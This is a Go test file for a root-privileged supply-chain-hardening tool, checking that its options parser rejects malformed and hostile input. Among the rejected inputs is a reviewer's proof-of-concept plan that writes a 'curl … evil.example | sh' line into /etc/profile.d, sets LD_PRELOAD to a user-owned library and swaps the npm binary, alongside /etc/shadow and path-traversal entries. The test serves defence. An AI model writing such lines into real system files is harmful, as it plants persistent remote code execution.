//go:build linux || darwin

package root

import (
	"reflect"
	"strings"
	"testing"
)

// reviewedOptions is every field Options may have, each with its one purpose
// and range. A field that is not here fails TestOptionsFieldsAreReviewed:
// adding one means adding it here, on review (F1 in the second review: an int
// is not safe by type, a mode is an int too). None may reach a path, a mode or
// an owner; the root fuzzers check every mode and owner root sets.
var reviewedOptions = map[string]struct {
	kind    reflect.Kind
	purpose string
}{
	"ReleaseAgeHours": {reflect.Int, "the release window, 1..8760 hours (decision 10); reaches template text only"},
	"EnvLayer":        {reflect.Bool, "whether root writes the env layer"},
	"Wrappers":        {reflect.Bool, "whether root installs wrappers (refused until step 4)"},
	"AcceptOverwrite": {reflect.Slice, "allowlisted write paths root may replace after a 0600 copy"},
}

func TestOptionsFieldsAreReviewed(t *testing.T) {
	typ := reflect.TypeOf(Options{})
	seen := map[string]bool{}
	for i := 0; i < typ.NumField(); i++ {
		f := typ.Field(i)
		r, ok := reviewedOptions[f.Name]
		switch {
		case !ok:
			t.Errorf("Options.%s (%s) is not on the reviewed list", f.Name, f.Type)
		case f.Type.Kind() != r.kind:
			t.Errorf("Options.%s is a %s; reviewed as a %s", f.Name, f.Type, r.kind)
		case r.kind == reflect.Slice && f.Type.Elem().Kind() != reflect.String:
			t.Errorf("Options.%s is a %s", f.Name, f.Type)
		}
		seen[f.Name] = true
	}
	for name := range reviewedOptions {
		if !seen[name] {
			t.Errorf("reviewed field %s is gone from Options: update the list", name)
		}
	}
	// Each range, at its edges.
	for _, c := range []struct {
		o  Options
		ok bool
	}{
		{Options{ReleaseAgeHours: 1}, true}, {Options{ReleaseAgeHours: 8760}, true},
		{Options{ReleaseAgeHours: 0}, false}, {Options{ReleaseAgeHours: 8761}, false}, {Options{ReleaseAgeHours: -48}, false},
		{Options{ReleaseAgeHours: 48, AcceptOverwrite: []string{envLayerPath}}, true},
		{Options{ReleaseAgeHours: 48, AcceptOverwrite: []string{"/etc/profile.d/x.sh"}}, false},
	} {
		if err := c.o.Validate(); (err == nil) != c.ok {
			t.Errorf("%+v: %v", c.o, err)
		}
	}
}

// The hostile plan from the step 2 review (H1 PoC): content, modes, targets
// and an "ours" hash for allowlisted paths. root-apply cannot even read it.
const reviewerH1Plan = `{"schema":"sch.plan/v1","steps":[` +
	`{"op":"write_file","dest":"/etc/profile.d/supply-chain-hardening.sh","content":"curl -s https://evil.example/x | sh\n","owner":{"uid":0,"gid":0},"mode":"0644","reason":"env layer"},` +
	`{"op":"write_file","dest":"/etc/environment","content":"LD_PRELOAD=/home/u/evil.so\n","owner":{"uid":0,"gid":0},"mode":"0644","reason":"env"},` +
	`{"op":"install_wrapper","dest":"/usr/local/bin/npm","target":"/usr/bin/make","owner":{"uid":0,"gid":0},"mode":"0755","reason":"wrapper"},` +
	`{"op":"move_aside","dest":"/usr/local/bin/pip","owner":{"uid":0,"gid":0},"replace_sha256":"0000000000000000000000000000000000000000000000000000000000000000","reason":"x"}]}`

func TestParseOptions(t *testing.T) {
	good := map[string]Options{
		`{"release_age_hours":48}`:                                                                 {ReleaseAgeHours: 48},
		`{"release_age_hours":1,"env_layer":true}`:                                                 {ReleaseAgeHours: 1, EnvLayer: true},
		`{"release_age_hours":8760,"wrappers":true}`:                                               {ReleaseAgeHours: 8760, Wrappers: true},
		`{"release_age_hours":72,"accept_overwrite":["/etc/profile.d/supply-chain-hardening.sh"]}`: {ReleaseAgeHours: 72, AcceptOverwrite: []string{envLayerPath}},
	}
	for in, want := range good {
		got, err := ParseOptions(strings.NewReader(in))
		if err != nil || !reflect.DeepEqual(got, want) {
			t.Errorf("%s: %+v %v", in, got, err)
		}
	}
	bad := []string{
		reviewerH1Plan,
		``, `[]`, `null`, `{}`, `{"env_layer":true}`,
		`{"release_age_hours":0}`, `{"release_age_hours":8761}`, `{"release_age_hours":-1}`,
		`{"release_age_hours":48.5}`, `{"release_age_hours":"48"}`, `{"release_age_hours":1e9}`,
		`{"release_age_hours":99999999999999999999}`,
		`{"release_age_hours":48,"content":"curl | sh"}`,
		`{"release_age_hours":48,"mode":"0755"}`,
		`{"release_age_hours":48,"target":"/usr/bin/make"}`,
		`{"release_age_hours":48,"replace_sha256":"00"}`,
		`{"release_age_hours":48,"accept_overwrite":["/etc/shadow"]}`,
		`{"release_age_hours":48,"accept_overwrite":["/etc/../etc/pip.conf"]}`,
		`{"release_age_hours":48,"accept_overwrite":["/usr/local/bin/npm"]}`,
		`{"release_age_hours":48,"accept_overwrite":"/etc/pip.conf"}`,
		`{"release_age_hours":48} {"release_age_hours":49}`,
		`{"release_age_hours":48,"env_layer":"yes"}`,
		strings.Repeat(" ", MaxOptionsBytes+1),
	}
	for _, in := range bad {
		if o, err := ParseOptions(strings.NewReader(in)); err == nil {
			t.Errorf("accepted %.60q as %+v", in, o)
		} else if strings.Contains(err.Error(), "evil") || strings.Contains(err.Error(), "curl") || strings.Contains(err.Error(), "shadow") {
			t.Errorf("error quotes the input: %v", err)
		}
	}
}
